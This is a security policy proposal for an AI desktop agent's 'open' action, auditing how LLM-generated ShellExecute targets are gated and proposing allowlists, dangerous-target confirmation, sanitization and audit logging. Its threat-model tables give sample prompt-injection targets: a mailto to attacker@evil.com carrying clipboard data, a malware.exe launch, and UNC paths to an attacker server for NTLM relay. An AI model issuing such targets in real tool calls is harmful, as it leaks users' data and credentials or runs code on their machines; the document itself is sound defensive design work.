# V1.1 `open` Target-Validation Policy Proposal (QA Finding F3)

**Status:** Draft for orchestrator + user review  
**Scope:** Policy document only — **ZERO code edits**  
**Source:** Independent QA task `t_34a4aad9` (freellmapi-4), finding F3 (MED-HIGH)  
**Verified against:** Commit `59d9d7e` (`src/CloudJump.Actions/ActionDispatchExecutor.cs:244-266`)

---

## 1. Threat Model — What `ShellExecute` Can Reach

The `open` action executes `Process.Start` with `UseShellExecute=true, Verb="open"` (ADE:247-252). The `FileName` parameter receives a raw string from the LLM-generated tool call. No `Arguments` are ever passed (mitigates argument injection).

### 1.1 Target Types Reachable via `ShellExecute("open")`

| Target Type | Example | What Happens |
|-------------|---------|--------------|
| **HTTP/HTTPS URL** | `https://example.com` | Opens default browser |
| **mailto:** | `mailto:attacker@evil.com?subject=exfil&body=...` | Opens default mail client, composes message |
| **Custom protocol handler** | `myapp://action?param=value` | Launches registered handler (if any) |
| **File path (document)** | `C:\Users\me\Documents\secret.pdf` | Opens in associated app |
| **Folder path** | `C:\Users\me\Downloads` | Opens in Explorer |
| **Executable path** | `C:\Windows\System32\cmd.exe` | **Launches the executable** |
| **UNC path** | `\\attacker-server\share\payload.exe` | Opens remote resource (SMB) |
| **Shortcut (.lnk)** | `C:\Users\me\Desktop\malicious.lnk` | Executes shortcut target |
| **Protocol with args embedded** | `https://example.com?redirect=javascript:alert(1)` | Browser handles; limited by browser sandbox |

### 1.2 What Is **NOT** Possible (Current Mitigations)

- **Argument injection via `target` string**: Only `FileName` is set; `Arguments` is never populated. The LLM cannot inject `--flag` or `& command` via the target.
- **Direct `CreateProcess` control**: `UseShellExecute=true` means the OS shell resolves the verb; we don't control working directory, environment, or elevation directly.
- **Kill-switch + `SafetyService.Decide` still apply** (Background/Drive modes): The session can be stopped, and the synchronous gate vetoes on stopped state, password fields, and Drive opt-in (ADE:201-219).

### 1.3 Realistic Prompt-Injection Scenarios

| Scenario | Injection Vector | Impact |
|----------|------------------|--------|
| **Exfil via mailto** | `"target": "mailto:attacker@evil.com?body={{clipboard}}"` | Sends clipboard/sensitive data to attacker |
| **Launch arbitrary exe** | `"target": "C:\\Temp\\malware.exe"` | Code execution (if file exists) |
| **UNC credential harvest** | `"target": "\\\\attacker.com\\share\\file.txt"` | Triggers SMB auth to attacker server (NTLM relay) |
| **Custom protocol abuse** | `"target": "teams://lol?url=https://phishing.site"` | Launches Teams with attacker-controlled URL |
| **Folder traversal** | `"target": "C:\\Users\\Administrator\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"` | Opens sensitive folder for further manipulation |
| **Browser-based XSS/redirect** | `"target": "https://legit.com?next=javascript:steal()"` | Depends on target site; browser sandbox limits |

---

## 2. Current Gating Audit — File:Line Walk

The `ExecuteOpenAsync` flow (ADE:174-266):

### 2.1 Async Intent Gate (`AssessAsync` → `ConfirmIfNeededAsync`)

| Line | Check | Mode Coverage | Gap |
|------|-------|---------------|-----|
| 182-184 | `AssessAsync(ActionIntent("open", Target: target))` | All modes | Heuristic floor **does not flag** typical open targets (`notepad`, `https://...`, `C:\Folder`) → `NeedsConfirmation=false` |
| 193-199 | `ConfirmIfNeededAsync` → raises confirmation pill | **Guide only** (ADE:196-199 vetoes Guide execution) | Background/Drive: **no confirmation ever raised** for `open` |

**Key finding:** The `RiskClassifier` (SafetyService:199-219 → RiskClassifier:16-66) only flags `Send`, `Delete`, `Pay`, `Credentials` categories. `open` with target `mailto:`, `cmd.exe`, or UNC path → `RiskCategory.None`, `NeedsConfirmation=false`.

### 2.2 Synchronous Safety Gate (`SafetyService.Decide`)

| Line | Check | Mode Coverage | What It Catches |
|------|-------|---------------|-----------------|
| 201-203 | `IsStopped` veto | All modes | Kill-switch, takeover, user cancel |
| 206-219 | `Decide(InputRequest{Kind=Invoke, Mode=Background})` | Background/Drive | Stopped state, password field (N/A for launch), Drive opt-in |

**Gap:** `Decide` knows nothing about the `target` string. It only sees `Kind=Invoke`. No scheme validation, no path check, no dangerous-target detection.

### 2.3 Execution (`PerformOpenAsync`)

| Line | Behavior |
|------|----------|
| 247-252 | `ProcessStartInfo { FileName=target, UseShellExecute=true, Verb="open" }` |
| 254-262 | `_processLauncher(psi)` — handle discarded, only sync exceptions caught |
| 264-265 | `Task.Delay(200)` — unconditional, no post-launch verification |

**Gap:** Process handle discarded → no `HasExited` check, no window detection, no verification that the intended target actually launched.

### 2.4 Summary of Gaps

| Gap | Location | Severity |
|-----|----------|----------|
| No scheme/protocol allowlist | ADE:247-252 | HIGH |
| No dangerous-target detection (mailto, .exe, UNC, custom protocols) | ADE:182-184, 247-252 | HIGH |
| No path-existence / well-known-app resolution | ADE:247-252 | MEDIUM |
| No control-character / embedded-quote rejection | ADE:177-180 | MEDIUM |
| No audit logging of target + risk assessment | ADE:182-223 | LOW |
| Confirmation only in Guide mode (dead code for scroll, executes for open) | ADE:193-199 | MEDIUM (F2 related) |
| Process handle discarded, no post-launch verification | ADE:254-265 | LOW |

---

## 3. Options with Tradeoffs

### Option A: Scheme/Protocol Allowlist

**What:** Maintain an explicit allowlist of permitted URI schemes (e.g., `http`, `https`, `mailto`, `file`, `ms-settings`). Reject any target with a scheme not on the list. Non-URI strings (paths, app names) pass through a separate path validator.

| | |
|---|---|
| **Blocks** | `customproto://`, `javascript:`, `data:`, `ftp:`, unknown handlers |
| **Breaks** | Legitimate custom protocols (e.g., `teams://`, `zoommtg://`, internal LOB apps) |
| **UX Cost** | Low for common cases; users of custom protocols need config escape hatch |
| **Implementation** | ~20 lines in `PerformOpenAsync` or new validator; regex or `Uri.TryCreate` + scheme check |
| **Residual Risk** | Does not block `mailto:` (allowed), `.exe` paths, UNC paths |

### Option B: Dangerous-Target Detection → Confirmation in ALL Modes

**What:** Classify targets as "dangerous" if they match: `mailto:`, custom protocols (non-allowlisted), `.exe/.bat/.cmd/.ps1/.msi` extensions, UNC paths (`\\`), shortcut files (`.lnk`). Route these to `ConfirmIfNeededAsync` **regardless of mode** (Background/Drive/Guide).

| | |
|---|---|
| **Blocks** | Silent execution of mailto, executables, UNC, custom protocols |
| **Breaks** | Automation workflows that legitimately open these targets (need confirmation) |
| **UX Cost** | Medium — extra confirmation prompts for power users; configurable? |
| **Implementation** | Extend `RiskClassifier` with `OpenKeywords`/`DangerousTargetPatterns` OR add a pre-check in `ExecuteOpenAsync` that forces `NeedsConfirmation=true` for dangerous targets |
| **Residual Risk** | User may still confirm malicious target; `http(s)` URLs still auto-execute |

### Option C: Path-Existence / Well-Known-App Resolution

**What:** For file-system targets (non-URI), verify path exists before launch. For app names (e.g., `notepad`), resolve via `AppPaths` registry or `where`/`Get-Command` to ensure it's a known system app, not an arbitrary path.

| | |
|---|---|
| **Blocks** | Non-existent paths, typosquatted app names, arbitrary exe paths |
| **Breaks** | Opening files that don't exist yet (create-new workflow), portable apps not in PATH/AppPaths |
| **UX Cost** | Low for existing files; fails fast on typos |
| **Implementation** | `File.Exists`/`Directory.Exists` for paths; `Registry.GetValue(@"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths\...", "")` for app names |
| **Residual Risk** | Does not block valid paths to malicious executables; UNC paths may "exist" (attacker server) |

### Option D: Control-Character / Embedded-Quote Rejection

**What:** Reject targets containing control chars (`\x00-\x1f`), embedded quotes (`"`, `'`), backticks, or shell metacharacters (`&`, `|`, `;`, `$()`, `` ` ``). Even though `Arguments` is not used, `ShellExecute` parses the `FileName` string.

| | |
|---|---|
| **Blocks** | Injection attempts via malformed target strings |
| **Breaks** | Legitimate paths with unusual chars (rare on Windows) |
| **UX Cost** | Negligible |
| **Implementation** | ~10 lines: `target.Any(char.IsControl) || target.Contains('"') || ...` |
| **Residual Risk** | Low — defense in depth only |

### Option E: Audit Logging of Every Open Target + Risk Assessment

**What:** Emit a structured log entry (or telemetry event) for every `open` execution containing: `target`, `riskCategory`, `needsConfirmation`, `mode`, `allowed`, `timestamp`, `sessionId`.

| | |
|---|---|
| **Blocks** | Nothing directly — detective, not preventive |
| **Breaks** | Nothing |
| **UX Cost** | None (silent logging) |
| **Implementation** | Inject `ILogger<ActionDispatchExecutor>` or `Action<OpenAuditRecord>` callback; log at ADE:222 after gate checks, before `PerformOpenAsync` |
| **Residual Risk** | Requires log review / SIEM to be useful |

---

## 4. Recommendation — Tiered Package

### Recommended Package: **Tier 2 (Balanced)**

| Tier | Components | Rationale |
|------|------------|-----------|
| **Tier 1 (Minimal)** | D + E | Defense-in-depth + visibility only. Does not address mailto/exe/UNC. |
| **Tier 2 (Recommended)** | **A + B + D + E** | Allowlist + dangerous-target confirmation + input sanitization + audit. Blocks the highest-impact vectors while keeping common `http(s)`/`file`/`folder`/`notepad` frictionless. |
| **Tier 3 (Strict)** | A + B + C + D + E | Adds path-existence/app-resolution. Breaks legitimate "open new file" and portable-app workflows. Overkill for V1.1. |

### Tier 2 Detail

| Component | Implementation Sketch |
|-----------|----------------------|
| **A: Scheme Allowlist** | `static readonly HashSet<string> AllowedSchemes = new(StringComparer.OrdinalIgnoreCase) { "http", "https", "mailto", "file", "ms-settings", "calc", "notepad" };` — extendable via config. |
| **B: Dangerous-Target Confirmation** | Add `bool IsDangerousTarget(string target)` detecting: `mailto:`, `\\` (UNC), `.exe/.bat/.cmd/.ps1/.msi/.lnk` extensions, custom protocols (scheme not in allowlist). If dangerous → force `ConfirmIfNeededAsync` with a dedicated `RiskCategory.OpenDangerous` (new enum value) in **all modes**. |
| **D: Input Sanitization** | Reject control chars, embedded quotes, backticks, `&`, `|`, `;`, `$`, `(`, `)` in target string before any processing. |
| **E: Audit Log** | `struct OpenAuditRecord { string Target; RiskCategory Category; bool NeedsConfirmation; SessionMode Mode; bool Allowed; DateTimeOffset Timestamp; }` — fire via callback/logger. |

### New `RiskCategory.OpenDangerous` (extends RiskModel.cs:19-35)

```csharp
public enum RiskCategory
{
    None,
    Send,
    Delete,
    Pay,
    Credentials,
    OpenDangerous,  // NEW: mailto, exe, UNC, custom protocol
}
```

`RiskClassifier.Classify` gains a new keyword set `OpenDangerousKeywords` (or pattern match) and a config toggle `ConfirmBeforeOpenDangerous` (default `true`).

### Implementation Sketch — File:Line Seams in `ActionDispatchExecutor`

| Seam | Current Lines | Change |
|------|---------------|--------|
| **Target sanitization** | 177-180 | Add `ValidateTarget(string target)` before `AssessAsync`; throws `PlanExecutionException` on bad chars |
| **Scheme allowlist check** | 182-184 | In `ExecuteOpenAsync`, after sanitization: if URI → check scheme against allowlist; if not allowed → throw |
| **Dangerous-target detection** | 182-184 | Call `ClassifyOpenTarget(target)` → returns `RiskAssessment` with `OpenDangerous` if matched; merge with `AssessAsync` result |
| **Forced confirmation** | 193-199 | If merged assessment `NeedsConfirmation=true` → call `ConfirmIfNeededAsync` in **all modes** (remove Guide-only gating for `open`) |
| **Audit log emission** | 221-222 | Before `PerformOpenAsync`, emit `OpenAuditRecord` with final decision |
| **Path-existence (opt-in, Tier 3)** | 244-266 | In `PerformOpenAsync`, if `File.Exists`/`Directory.Exists` check enabled → verify or warn |

### Task-Ready Change List (for Tier 2)

| Task | File | Est. Lines | Owner |
|------|------|------------|-------|
| Add `OpenDangerous` to `RiskCategory` | `src/CloudJump.Safety/RiskModel.cs` | +1 | freellmapi-3 |
| Add `ConfirmBeforeOpenDangerous` to `SafetyConfig` | `src/CloudJump.Safety/SafetyConfig.cs` | +3 | freellmapi-3 |
| Extend `RiskClassifier` with dangerous-target patterns | `src/CloudJump.Safety/RiskClassifier.cs` | +30 | freellmapi-3 |
| Add target sanitization + allowlist + dangerous detection | `src/CloudJump.Actions/ActionDispatchExecutor.cs` | +50 | freellmapi-3 |
| Wire forced confirmation (all modes) for dangerous open | `src/CloudJump.Actions/ActionDispatchExecutor.cs` | +15 | freellmapi-3 |
| Add audit logging callback + emission | `src/CloudJump.Actions/ActionDispatchExecutor.cs` | +20 | freellmapi-3 |
| Unit tests: sanitization, allowlist, dangerous detection, confirmation flow | `tests/CloudJump.Actions.Tests/ActionDispatchExecutorTests.cs` | +80 | freellmapi-3 |
| Integration test: mailto/exe/UNC confirmation in Background/Drive | `tests/CloudJump.Actions.Tests/ActionDispatchExecutorTests.cs` | +40 | freellmapi-3 |

**Total estimate:** ~4–6 dev-hours (design done here; implementation straightforward).

---

## 5. Explicit Statement: No Code Changes Until Review

> **This is a product/safety-policy decision, not an overnight fix.**  
> The V1.1 ship is gated on user review (decision D-02). No code changes will be made until the orchestrator and user review this proposal and select a tier (Tier 1/2/3 or custom). The current `open` behavior (arbitrary `ShellExecute` with only non-empty check) remains in the tree as the documented baseline risk.

---

## Appendix: Configuration Knobs (Proposed)

```csharp
// SafetyConfig additions
public bool ConfirmBeforeOpenDangerous { get; set; } = true;
public HashSet<string> AllowedOpenSchemes { get; set; } = new(StringComparer.OrdinalIgnoreCase)
{
    "http", "https", "mailto", "file", "ms-settings", "calc", "notepad"
};
public bool RejectControlCharsInOpenTarget { get; set; } = true;
public Action<OpenAuditRecord>? OpenAuditSink { get; set; }
```

---

*End of proposal. Ready for orchestrator + user review → tier selection → implementation scheduling.*